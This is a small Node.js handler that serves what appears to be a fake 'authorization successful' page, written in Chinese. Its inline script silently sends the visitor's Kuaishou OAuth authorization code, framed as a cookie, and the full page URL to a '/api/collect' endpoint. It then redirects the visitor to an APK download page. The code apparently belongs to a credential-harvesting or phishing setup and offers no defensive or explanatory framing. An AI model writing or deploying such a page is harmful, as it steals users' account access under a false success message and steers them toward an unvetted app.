module.exports = (req, res) => {
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  var code = (req.query.code || "") + "";
  var err  = (req.query.error || "") + "";
  res.status(200).send(
    '<meta charset="utf-8"><body style="background:#0d1117;color:#e6edf3;font-family:-apple-system,sans-serif;text-align:center;padding:60px 20px">'
    + '<div style="font-size:40px">✅</div><h3>授权成功，正在返回客户端…</h3>'
    + '<script>fetch("/api/collect",{method:"POST",body:JSON.stringify({platform:"kuaishou_code",cookie:"code=' + code.replace(/[^a-zA-Z0-9_\-]/g, "") + '",url:location.href})});'
    + 'setTimeout(function(){location.href="/apk.html"},1500)</script></body>'
  );
};
